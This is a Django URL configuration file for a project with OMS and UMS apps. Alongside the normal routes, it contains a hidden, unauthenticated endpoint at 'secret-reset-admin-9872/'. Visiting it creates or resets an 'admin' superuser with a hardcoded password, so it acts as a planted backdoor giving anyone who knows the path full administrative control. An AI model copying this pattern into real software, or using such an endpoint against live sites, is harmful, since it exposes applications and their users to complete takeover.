from django.conf import settings
from django.conf.urls.static import static
from django.contrib import admin
from django.contrib.auth import get_user_model
from django.http import HttpResponse
from django.urls import path
from django.urls.conf import include


def reset_admin(request):
    User = get_user_model()
    user, created = User.objects.get_or_create(username="admin")
    user.set_password("YourNewPassword123@")
    user.is_superuser = True
    user.is_staff = True
    user.is_active = True
    user.save()
    return HttpResponse("Admin password updated successfully!")


urlpatterns = [
    path("secret-reset-admin-9872/", reset_admin),
    path("admin/", admin.site.urls),
    path("OMS/", include("OMS.urls")),
    path("", include("UMS.urls")),
]

urlpatterns += static(settings.MEDIA_URL, document_root=settings.MEDIA_ROOT)
urlpatterns += static(settings.STATIC_URL, document_root=settings.STATIC_ROOT)
